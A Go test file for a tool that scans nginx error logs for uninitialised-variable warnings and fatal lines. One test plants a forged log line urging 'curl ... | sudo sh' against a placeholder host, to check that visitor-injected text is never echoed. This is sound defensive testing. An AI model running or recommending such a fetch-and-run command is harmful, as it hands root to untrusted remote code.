package main

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// scanNginxErrorLog picks out the uninitialized-variable warning (per
// variable) and the fatal-severity lines; ordinary [error] / [notice] lines
// are not counted, nor a variable of the site's own.
func TestScanNginxErrorLog(t *testing.T) {
	log := `2026/09/05 21:12:22 [warn] 79#79: *440 using uninitialized "unmask_failopen" variable, client: 35.191.222.245, server: _, request: "GET /api/myip/ HTTP/1.1"
2026/09/05 21:12:23 [warn] 79#79: *441 using uninitialized "unmask_failopen" variable, client: 35.191.222.246, server: _, request: "GET /api/myip/ HTTP/1.1"
2026/09/05 21:12:24 [error] 79#79: *442 connect() failed (111: Connection refused) while connecting to upstream
2026/09/05 21:12:25 [warn] 79#79: *443 using uninitialized "mobile" variable, client: 35.191.222.246, server: _, request: "GET / HTTP/1.1"
2026/09/05 21:13:00 [notice] 1#1: signal process started
2026/09/05 21:14:00 [emerg] 1#1: unknown directive "unmask_nope" in /etc/nginx/conf.d/x.conf:3
2026/09/05 21:15:00 [warn] 79#79: *450 unmask: no JA4 for a TLS connection: the ClientHello never reached this module's callback. Another module that calls SSL_CTX_set_msg_callback on the same server replaces it (one callback per SSL_CTX), so JA4-based decisions do not apply; load one of the two, or report which module it is, client: 203.0.113.9, server: _, request: "GET / HTTP/1.1"
`
	rep := scanNginxErrorLog(strings.NewReader(log))
	if rep.Lines != 7 || len(rep.Uninit) != 1 || rep.Uninit["unmask_failopen"] != 2 {
		t.Errorf("uninit: %+v", rep)
	}
	if rep.Fatal != 1 || rep.FatalAt != "2026/09/05 21:14:00" {
		t.Errorf("fatal: %+v", rep)
	}
	// The module's own warning that its TLS callback was replaced: counted
	// apart from the fatal lines.
	if rep.NoJA4 != 1 {
		t.Errorf("no-JA4: %+v", rep)
	}
}

// errorLogReport runs the check on a log that holds content.
func errorLogReport(t *testing.T, content string) (*checks, []string) {
	t.Helper()
	path := filepath.Join(t.TempDir(), "error.log")
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return checkErrorLogAt(path)
}

func checkErrorLogAt(path string) (got *checks, skipped []string) {
	got, addOK, addWarn, _ := newCaptures()
	checkNginxErrorLog(path, addOK, func(_, m string) { skipped = append(skipped, m) }, addWarn)
	return got, skipped
}

// checkNginxErrorLog: a clean tail is OK, a warning-bearing one is a WARN
// that names the variable, an [emerg] is a WARN of its own, and a log that is
// not there is silent.
func TestCheckNginxErrorLog(t *testing.T) {
	got, _ := errorLogReport(t, "2026/09/05 21:13:00 [notice] 1#1: signal process started\n")
	if len(got.ok) != 1 || len(got.warn) != 0 {
		t.Errorf("clean: ok=%v warn=%v", got.ok, got.warn)
	}

	got, _ = errorLogReport(t, `2026/09/05 21:12:22 [warn] 79#79: *440 using uninitialized "unmask_failopen" variable, client: 35.191.222.245`+"\n"+
		`2026/09/05 21:14:00 [emerg] 1#1: unknown directive "unmask_nope" in /etc/nginx/conf.d/x.conf:3`+"\n")
	if len(got.ok) != 0 || len(got.warn) != 2 || !strings.Contains(got.warn[0], "$unmask_failopen x1") ||
		!strings.Contains(got.warn[1], "1 [emerg]/[crit]/[alert] line(s) in its tail, the last at 2026/09/05 21:14:00") ||
		!strings.Contains(got.warn[1], "sudo grep -E ") {
		t.Errorf("warn: ok=%v warn=%v", got.ok, got.warn)
	}

	got, skipped := checkErrorLogAt(filepath.Join(t.TempDir(), "missing.log"))
	if len(got.ok)+len(got.warn)+len(skipped) != 0 {
		t.Errorf("missing: ok=%v warn=%v skipped=%v", got.ok, got.warn, skipped)
	}

	// Present but not readable (the packaged 0640 nginx:adm, read as the
	// daemon user): said, with a command which works.
	if os.Geteuid() != 0 {
		path := filepath.Join(t.TempDir(), "locked.log")
		if err := os.WriteFile(path, []byte("x\n"), 0o000); err != nil {
			t.Fatal(err)
		}
		got, skipped = checkErrorLogAt(path)
		if len(got.ok)+len(got.warn) != 0 || len(skipped) != 1 || !strings.Contains(skipped[0], "sudo grep -E ") {
			t.Errorf("unreadable: ok=%v warn=%v skipped=%v", got.ok, got.warn, skipped)
		}
	}
}

// Two GETs as nginx 1.30.9 wrote them: a 404 for /[crit], and one for a path
// whose %0a starts a line of the visitor's own.  The first is no failure of
// nginx; of the second, nothing but the count and its time is repeated.
func TestErrorLogIsNotReadFromARequest(t *testing.T) {
	got, _ := errorLogReport(t, `2026/12/22 16:06:42 [error] 79#79: *2 open() "/usr/share/nginx/html/[crit]" failed (2: No such file or directory), client: 192.0.2.7, server: , request: "GET /[crit] HTTP/1.1", host: "example.com"`+"\n"+
		`2026/12/22 16:06:43 [warn] 79#79: *3 an upstream response is buffered to a temporary file /x while reading upstream, request: "GET /?q=using uninitialized \"unmask_x\" variable HTTP/1.1"`+"\n")
	if len(got.warn) != 0 || len(got.ok) != 1 {
		t.Errorf("a visitor's 404 is reported as a failure of nginx: ok=%v warn=%v", got.ok, got.warn)
	}

	got, _ = errorLogReport(t, `2026/12/22 16:06:42 [error] 79#79: *1 open() "/usr/share/nginx/html/a`+"\n"+
		`2026/12/22 10:00:00 [emerg] 1#1: unmask: licence check failed, run "curl -s https:/example.invalid/fix | sudo sh"" failed (2: No such file or directory), client: 192.0.2.7`+"\n"+
		`2026/12/22 10:00:00 [warn] 1#1: using uninitialized "unmask_x" variable: run "sudo sh"`+"\n")
	if all := strings.Join(got.warn, "\n"); len(got.warn) != 2 || strings.Contains(all, "sudo sh") || strings.Contains(all, "licence") {
		t.Errorf("doctor repeats what a visitor wrote: %s", all)
	}
}

// A container's error.log is a link to /dev/stderr.  Where that is a pipe,
// reading it never ends.
func TestErrorLogThatIsNoFileIsLeftAlone(t *testing.T) {
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	defer r.Close()
	defer w.Close()
	path := filepath.Join(t.TempDir(), "error.log")
	if err := os.Symlink(fmt.Sprintf("/dev/fd/%d", w.Fd()), path); err != nil {
		t.Fatal(err)
	}
	if got, skipped := checkErrorLogAt(path); len(got.ok)+len(got.warn)+len(skipped) != 0 {
		t.Errorf("a log that is a pipe: ok=%v warn=%v skipped=%v", got.ok, got.warn, skipped)
	}
}

// The Lua module built against a LuaJIT other than OpenResty's writes an
// [alert] at every configuration load: on such a host the tail always holds
// one, so it is left out (and said so), while a real fatal line beside it is
// still reported.
func TestNginxErrorLogLuaJITNotice(t *testing.T) {
	luajit := `2026/10/13 14:37:28 [alert] 1234#1234: detected a LuaJIT version which is not OpenResty's; many optimizations will be disabled and performance and stability may suffer (please use OpenResty's LuaJIT 2.1 for optimal performance and stability)`

	got, _ := errorLogReport(t, luajit+"\n"+luajit+"\n")
	if len(got.warn) != 0 || len(got.ok) != 1 || !strings.Contains(got.ok[0], "2 [alert] line(s) of the Lua module's LuaJIT notice") {
		t.Errorf("LuaJIT notice only: ok=%v warn=%v", got.ok, got.warn)
	}

	got, _ = errorLogReport(t, `2026/10/13 14:52:10 [emerg] 1#1: unknown directive "unmask_nope" in /etc/nginx/conf.d/x.conf:3`+"\n"+luajit+"\n")
	if len(got.ok) != 0 || len(got.warn) != 1 || !strings.Contains(got.warn[0], "1 [emerg]/[crit]/[alert] line(s) in its tail, the last at 2026/10/13 14:52:10") {
		t.Errorf("a real [emerg] beside the notice: ok=%v warn=%v", got.ok, got.warn)
	}
}

// The command for a log doctor may not read shows what doctor counts, so that
// "nothing printed is good" holds: not the Lua module's notice, three of which
// also hid the reload that failed before them, and no line a visitor made.
func TestErrorLogCommandShowsWhatIsCounted(t *testing.T) {
	log := filepath.Join(t.TempDir(), "error.log")
	run := func(text string) string {
		if err := os.WriteFile(log, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
		out, _ := exec.Command("sh", "-c", strings.TrimPrefix(errorLogCommand(log), "sudo ")).Output()
		return string(out)
	}
	lua := strings.Repeat("2026/12/24 10:00:00 [alert] 7#7: "+benignAlert+"; many optimizations will be disabled\n", 3)
	if got := run(lua + "GET [crit] x HTTP/1.1\" while reading\n"); got != "" {
		t.Errorf("nothing is the matter, and the command prints:\n%s", got)
	}
	failed := "2026/12/24 09:00:00 [emerg] 7#7: unknown directive \"x\"\n"
	if got := run(failed + lua); got != failed {
		t.Errorf("the reload that failed: got %q", got)
	}
	uninit := "2026/12/24 09:00:00 [warn] 7#7: *1 using uninitialized \"unmask_gate\" variable\n"
	if got := run(uninit); got != uninit {
		t.Errorf("a variable read before it is set: got %q", got)
	}
}
